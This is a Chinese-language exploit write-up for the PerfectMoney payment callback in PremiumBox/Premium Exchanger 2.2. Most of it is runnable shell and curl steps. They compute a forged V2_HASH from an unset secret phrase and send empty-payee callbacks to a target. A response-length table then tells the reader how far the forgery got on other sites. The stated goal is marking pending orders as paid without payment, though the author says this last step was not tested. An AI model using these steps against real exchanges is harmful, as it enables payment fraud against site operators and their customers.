# PremiumBox PerfectMoney 商户回调：空密钥验签伪造 + 卖家账户校验空对空绕过

## 0. 适用面 / 指纹
- 产品：PremiumBox / Premium Exchanger 2.2（PHP），支付插件目录 `merchants/perfectmoney/index.php`。
- 回调入口：`/merchant-<channel>_status.html`（例：`/merchant-perfectmoney_status.html`、`/merchant-advcash_status.html`）。
- 同族可先跑 advcash 做对照：若 advcash 回 18B `Error control sign`，说明该支 `SCI_SECRET` 是非空真实值，空密钥路不通；PerfectMoney 支才看是否空短语。

## 1. 源码缺陷三连（merchants/perfectmoney/index.php，约 203–272 行）
1) **hash 后缀门槛不存在**：handler 名虽拼了 `hash_url($id)`，但目标实例 `hash_url('perfectmoney')` 实际返回空串 ⇒ 无需 hash 后缀即可匿名进入 `merchant_status()` 函数体。
2) **空短语无短路**：
```php
if( $sV2Hash != strtoupper( md5( $iPaymentID.':'.$sPayeeAccount.':'.$dPaymentAmount.':'.$sPaymentUnits
    .':'.$iPaymentBatch.':'.$sPayerAccount.':'.strtoupper( md5( is_deffin($m_defin,'PM_ALTERNATE_PHRASE') ) )
    .':'.$sTimeStampGMT ) ) ){ $this->logs('Invalid control signature'); die('Invalid control signature'); }
```
`PM_ALTERNATE_PHRASE` 未配置时 `is_deffin()` 返空串，`md5('')` 照常参与哈希、没有"密钥为空则拒绝"的分支 ⇒ 验证者可自算。
（`merch_class.php:44-72` 的 `settingtext` 只把空配置渲染成红字 `Config file is not configured`，既不注销 hook 也不阻断验签。）
3) **卖家账户空对空**：`PAYEE_ACCOUNT` 传空 ⇒ `substr('',0,1)=''` ⇒ 查 `PM__ACCOUNT`（同样未配置）得 `''` ⇒ `''==''` 通过卖家账户比对。

## 2. 前置条件
- 该实例存在 `status==1` 的 perfectmoney 商户插件（判据：GET 该 URL 回 200 而**不是** 501/0B）。
- 该实例 `PM_ALTERNATE_PHRASE` 未配置（判据：空口令签名被接受、错误口令被拒，见步骤 4 的真假分叉）。
- 想走到最后一步 `set_bid_status('realpay')`，还需要一张 `m_in='perfectmoney'` 且 `status='new'` 的订单 id（本条未取得活单，这一步未实测）。

## 3. 三步复现

### 步骤 1｜入口可达性（判 hash 门槛是否存在）
```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' \
  https://<target>/merchant-perfectmoney_status.html
# 期望 200 / 27B「Invalid currency of payment」
```
该文案落在 `merchant_status()` 第一道币种白名单（`in_array($sPaymentUnits, ['USD','EUR','OAU','BTC'])`），能回它说明 action 已注册且已进入函数体 ⇒ 无 hash 后缀门槛。

### 步骤 2｜空口令自算 V2_HASH
```bash
ALT=$(printf '%s' "" | md5sum | cut -d' ' -f1 | tr 'a-z' 'A-Z')   # D41D8CD98F00B204E9800998ECF8427E
V2=$(printf '%s' "999999999:U12345678:1.00:USD:ZZQTEST001:U87654321:${ALT}:1700000000" \
     | md5sum | cut -d' ' -f1 | tr 'a-z' 'A-Z')
```
公式：`V2 = upper(md5( PAYMENT_ID:PAYEE_ACCOUNT:PAYMENT_AMOUNT:PAYMENT_UNITS:PAYMENT_BATCH_NUM:PAYER_ACCOUNT:upper(md5(PHRASE)):TIMESTAMPGMT ))`；外层字段按**提交原值**拼接（`U12345678` 大小写敏感）。

### 步骤 3｜两次投递，定位卡点
```bash
# 3a) 带真实 payee：验签若通过 → 28B「Invalid the seller s account」
curl -s --noproxy '*' -X POST \
  --data-urlencode "PAYEE_ACCOUNT=U12345678" --data-urlencode "PAYMENT_ID=999999999" \
  --data-urlencode "PAYMENT_AMOUNT=1.00" --data-urlencode "PAYMENT_UNITS=USD" \
  --data-urlencode "PAYMENT_BATCH_NUM=ZZQTEST001" --data-urlencode "PAYER_ACCOUNT=U87654321" \
  --data-urlencode "TIMESTAMPGMT=1700000000" --data-urlencode "V2_HASH=$V2" \
  https://<target>/merchant-perfectmoney_status.html

# 3b) PAYEE_ACCOUNT 传空（按空 payee 段重算 V2）：
#     期望 46B「The application does not exist or the wrong ID」= 已执行到订单查找
```

### 步骤 4｜真假分叉（决定性判据，排除 WAF 统一伪造层）
同参数只把 `V2_HASH` 换成错误口令算出的值（`upper(md5('zzqwrongphrase'))`）：
```
实验组（空口令）  → 200 / 46B  "...The application does not exist or the wrong ID"
对照组（错误口令）→ 200 / 25B  "...Invalid control signature"
```
长度逐字节可分（46B/28B vs 25B），稳定复现。

## 4. 响应长度速查（换站照这个读位置）
| 长度 / 文案 | 含义 |
|---|---|
| 501 / 0B | 该 channel 未启用或 action 未注册 |
| 27B `Invalid currency of payment` | 已进函数体（hash 门槛不存在），币种白名单未过 |
| 25B `Invalid control signature` | 验签失败 ⇒ 短语非空，空密钥路径不通（换实例/换 channel） |
| 28B `Invalid the seller s account` | **验签已过**，仅 payee 不匹配 |
| 46B `The application does not exist or the wrong ID` | **验签 + 卖家账户校验全过**，已到 `get_data_merchant_for_id()` 的 err>0 分支 |
| `Completed` | `set_bid_status('realpay')` 已执行（需 `m_in` 匹配且 `status='new'` 的活单） |

## 5. 影响与未跨过的门槛（如实）
- 已证：无需 hash 后缀、无需任何登录/会话；空短语自算签名通过 MD5 验签；`PAYEE_ACCOUNT` 传空绕过卖家账户校验，请求一路执行到订单查找分支。
- 未证：最后一步 `set_bid_status('realpay')` 需要一张 `m_in='perfectmoney'` 且 `status='new'` 的订单 id；本轮无活单（旧自控单已删、探针会话未登录），**未实测把订单打成已付款态**。
- 定级 high：缺口在资金回调验签层，若存在待支付单即可伪造入金；但需活单才闭环。
- **证伪条件**：若该实例配的是非空 `PM_ALTERNATE_PHRASE`，同参数空口令必然回 25B `Invalid control signature`；实测回 46B/28B，证伪条件未触发。

## 6. 失败 / 假阴性常见原因
1. 外层字段写成小写或做了额外 url 编码差异 → 哈希对不上，误判"短语非空"。
2. 忘记内层也要 `upper(md5(phrase))`（双层 upper）。
3. 只发带真 payee 的包就收工 → 停在 28B，误判"只是账户不匹配"；必须补 3b 空 payee。
4. 未做步骤 4 的错误口令对照 → 无法排除"WAF 统一返回伪造文案"。
5. 用 advcash 支的结论外推：advcash 的 `SCI_SECRET` 是非空真实值（实测三种自算全回 18B `Error control sign`），两支不能互推。